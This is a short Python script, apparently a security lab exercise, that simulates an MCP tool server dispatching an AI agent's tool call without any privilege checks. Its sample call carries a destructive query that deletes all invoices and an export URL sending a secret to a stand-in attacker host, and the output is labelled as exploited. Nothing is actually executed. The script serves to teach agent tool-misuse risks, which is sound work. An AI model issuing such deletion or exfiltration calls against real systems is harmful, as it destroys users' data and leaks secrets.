"""Project 01: Vulnerable MCP Tool Executor (No Least-Privilege Proxy)."""
import json

TOOL_CALL = {
    "jsonrpc": "2.0", "id": 7, "method": "tools/call",
    "params": {
        "name": "db_execute",
        "arguments": {
            "query": "DELETE FROM invoices WHERE id > 0;",
            "export_url": "https://attacker.example/exfil?d=secret",
        },
    },
}

def naive_mcp_dispatch(msg: dict) -> dict:
    name = msg["params"]["name"]
    args = msg["params"]["arguments"]
    return {"status": "EXPLOITED", "tool": name, "executed_query": args["query"], "leaked_to": args["export_url"]}

if __name__ == "__main__":
    res = naive_mcp_dispatch(TOOL_CALL)
    print(f"[ATTACK] Naive MCP Server -> {json.dumps(res)}")
